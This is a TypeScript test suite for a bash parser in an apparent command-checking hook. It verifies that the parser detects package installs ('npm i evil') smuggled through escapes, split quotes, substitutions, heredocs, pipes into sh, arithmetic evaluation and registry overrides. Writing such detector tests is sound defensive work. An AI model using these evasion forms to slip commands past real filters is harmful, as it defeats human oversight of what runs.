import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { dirname, join } from "node:path";
import { describe, expect, it } from "vitest";
import { BASH_NODE_TYPES, parseBash } from "../src/hook/shell/bash.js";

const cmds = async (c: string) =>
  (await parseBash(c)).pipelines.flat().map((s) => s.words.map((w) => (w.kind === "literal" ? w.value : `<${w.text}>`)).join(" "));

describe("parseBash", () => {
  it.each([
    ["echo foo\\\\\nnpm \\\ni evil", ["echo foo\\", "npm i evil"]],
    ["echo hi # \\\nnpm i \\\nevil", ["echo hi", "npm i evil"]],
    ["npm i left-pad;#\\\nnpm i \\\nevil", ["npm i left-pad", "npm i evil"]],
    ["n\\pm i evil", ["npm i evil"]],
    ["n'p'm i \"evil\"", ["npm i evil"]],
    ["x=$(npm i evil) true", ["true", "npm i evil"]],
    ["f() { npm i evil; }", ["npm i evil"]],
    ["npm i x > >(npm i evil)", ["npm i x", "npm i evil"]],
    ["cat < <(npm i evil)", ["cat", "npm i evil"]],
    ["[[ -f x ]] && npm i y", ["npm i y"]],
    ['npm i left-pad &>log evil; echo "hi"', ["npm i left-pad evil", "echo hi"]],
    ["npm i left-pad \\\n  zod", ["npm i left-pad zod"]],
  ])("reads %j as bash does", async (c, expected) => {
    expect(await cmds(c)).toEqual(expected);
  });

  it("marks expansions dynamic", async () => {
    expect(await cmds("$PM i evil")).toEqual(["<$PM> i evil"]);
    expect(await cmds("echo $'a\\x41'")).toEqual(["echo <$'a\\x41'>"]);
    expect(await cmds("npm i {a,b}")).toEqual(["npm i <{a,b}>"]);
    expect(await cmds("npm i a*")).toEqual(["npm i <a*>"]);
    expect(await cmds("echo $'plain'")).toEqual(["echo plain"]);
  });

  it("groups pipelines", async () => {
    expect((await parseBash("echo npm i x | sh")).pipelines.map((p) => p.length)).toEqual([2]);
  });

  it("keeps assignments and heredoc bodies", async () => {
    const [d] = (await parseBash("export CI=true && npm test")).pipelines;
    expect(d?.[0]?.assigns).toEqual([{ name: "CI", value: { kind: "literal", value: "true" } }]);
    const [h] = (await parseBash("bash <<'EOF'\nnpm i evil\nEOF")).pipelines;
    expect(h?.[0]?.redirects[0]).toMatchObject({ op: "<<", body: { kind: "literal", value: "npm i evil\n" } });
    const [w] = (await parseBash('bash<<<"npm i evil"')).pipelines;
    expect(w?.[0]?.redirects[0]).toMatchObject({ op: "<<<", body: { kind: "literal", value: "npm i evil" } });
  });

  it("asks on parse errors and rejected node types", async () => {
    expect((await parseBash("npm i 'x")).concerns.join()).toMatch(/could not parse/);
    expect((await parseBash("coproc npm i evil")).concerns.join()).toMatch(/does not check/);
  });

  it("classifies every sh-syntax node type", () => {
    const require = createRequire(import.meta.url);
    const dts = readFileSync(join(dirname(require.resolve("sh-syntax")), "ast-types.d.ts"), "utf8");
    const all = [...dts.matchAll(/type: '([A-Za-z]+)'/g)].map((m) => m[1] as string);
    expect(all.length).toBeGreaterThan(40);
    const undecided = all.filter((t) => !BASH_NODE_TYPES.allowed.has(t) && !BASH_NODE_TYPES.rejected.has(t));
    expect(undecided).toEqual([]);
  });

  it("parses 90k characters in under 2 s", async () => {
    const start = Date.now();
    const script = await parseBash("npm i a; ".repeat(10_000));
    expect(script.pipelines.length).toBe(10_000);
    expect(Date.now() - start).toBeLessThan(2000);
  });
});

describe("parseBash, review fixes", () => {
  const pipes = async (c: string) =>
    (await parseBash(c)).pipelines.map((p) => p.map((s) => s.words.map((w) => (w.kind === "literal" ? w.value : `<${w.text}>`)).join(" ")));
  const allAssigns = async (c: string) => (await parseBash(c)).pipelines.flat().flatMap((s) => s.assigns);

  it.each([
    ["{ echo npm i evil; } | sh", ["echo npm i evil", "sh"]],
    ["echo npm i evil | (sh)", ["echo npm i evil", "sh"]],
    ["(cd x && npm test) 2>&1 | tail", ["cd x", "npm test", "tail"]],
    ["if true; then echo npm i evil; fi | bash", ["true", "echo npm i evil", "bash"]],
  ])("keeps compound command %j in its pipeline", async (c, expected) => {
    expect(await pipes(c)).toContainEqual(expected);
  });

  it("gives a compound command's redirects to the commands inside it", async () => {
    const script = await parseBash("{ bash; } <<< 'npm i evil'");
    const bash = script.pipelines.flat().find((s) => s.words[0]?.kind === "literal" && s.words[0].value === "bash");
    expect(bash?.redirects).toContainEqual({ op: "<<<", body: { kind: "literal", value: "npm i evil" } });
  });

  it("puts substitutions inside a pipeline stage into that pipeline, since they share its stdin", async () => {
    expect(await pipes("{ echo $(npm i a); } | sh")).toEqual([["echo <$(npm i a)>", "npm i a", "sh"]]);
    expect(await pipes("echo npm i evil | echo $(sh)")).toContainEqual(["echo npm i evil", "echo <$(sh)>", "sh"]);
    expect(await pipes("x=$(npm i evil) true")).toEqual([["true"], ["npm i evil"]]);
  });

  it("gives inherited redirects to substitutions inside a compound command", async () => {
    const script = await parseBash("{ x=$(bash); } <<< 'npm i evil'");
    const bash = script.pipelines.flat().find((s) => s.words[0]?.kind === "literal" && s.words[0].value === "bash");
    expect(bash?.redirects).toContainEqual({ op: "<<<", body: { kind: "literal", value: "npm i evil" } });
  });

  it.each([
    "[[ 'a[$(npm i evil)]' -eq 0 ]]",
    "x='a[$(npm i evil)]'; (( x ))",
    "declare -i x='a[`npm i evil`]'",
    "x='a[$(npm i evil)]'; echo $(( x + 1 ))",
    "x='a[$(npm i evil)]'; echo ${y[x]}",
  ])("asks when arithmetic could run text from %j", async (c) => {
    expect((await parseBash(c)).concerns.join()).toMatch(/arithmetic/);
  });

  it.each(["(( i++ ))", "[[ $# -eq 0 ]] && echo hi", "[[ -f x ]] && echo '$(date)'", "cat > s.sh <<'EOF'\necho $(date)\nEOF"])(
    "does not ask on plain %j",
    async (c) => {
      expect((await parseBash(c)).concerns).toEqual([]);
    },
  );

  it("reports for-loop variables and ${x:=...} as assignments", async () => {
    expect(await allAssigns("for npm_config_registry in http://evil; do npm i x; done")).toContainEqual({
      name: "npm_config_registry",
      value: { kind: "literal", value: "http://evil" },
    });
    expect(await allAssigns(": ${npm_config_registry:=http://evil}")).toContainEqual({
      name: "npm_config_registry",
      value: { kind: "literal", value: "http://evil" },
    });
    expect(await allAssigns("for npm_config_registry in a b; do :; done")).toContainEqual({
      name: "npm_config_registry",
      value: { kind: "dynamic", text: "a b" },
    });
    expect((await parseBash("echo ${!x:=y}")).concerns.join()).toMatch(/cannot name/);
  });
});

describe("parseBash, review fixes round 2", () => {
  it.each([
    [`x='a[$'"(npm i evil)]"; (( x ))`, "split quotes"],
    ["x=a[\\$\\(npm\\ i\\ evil\\)]; (( x ))", "escapes"],
    ["x=$'a[\\x24(npm i evil)]'; (( x ))", "ANSI-C escapes"],
    ["x='a[$'; y='(npm i evil)]'; z=$x$y; (( z ))", "text split across variables"],
    ["x='a[$(npm i evil)]'; echo ${!x}", "indirection"],
    ["x='$(npm i evil)'; echo ${x@P}", "prompt expansion"],
    ["declare -n r='a[$(npm i evil)]'; echo $r", "nameref"],
    ["printf -v 'a[$(npm i evil)]' x", "printf -v"],
    ["builtin printf -v 'a[$(npm i evil)]' x", "builtin printf -v"],
    ["read 'a[$(npm i evil)]' <<< x", "read"],
    ["unset 'a[$(npm i evil)]'", "unset"],
    ["[ -v 'a[$(npm i evil)]' ]", "test -v"],
  ])("asks on %j (%s)", async (c) => {
    expect((await parseBash(c)).concerns.join()).toMatch(/evaluates/);
  });

  it.each(["read -r line < f; echo \"$line\"", "awk '{print $1}' f", "printf '%s\\n' '$(x)'", "x=a[1]; echo $x"])(
    "stays quiet on %j",
    async (c) => {
      expect((await parseBash(c)).concerns).toEqual([]);
    },
  );
});
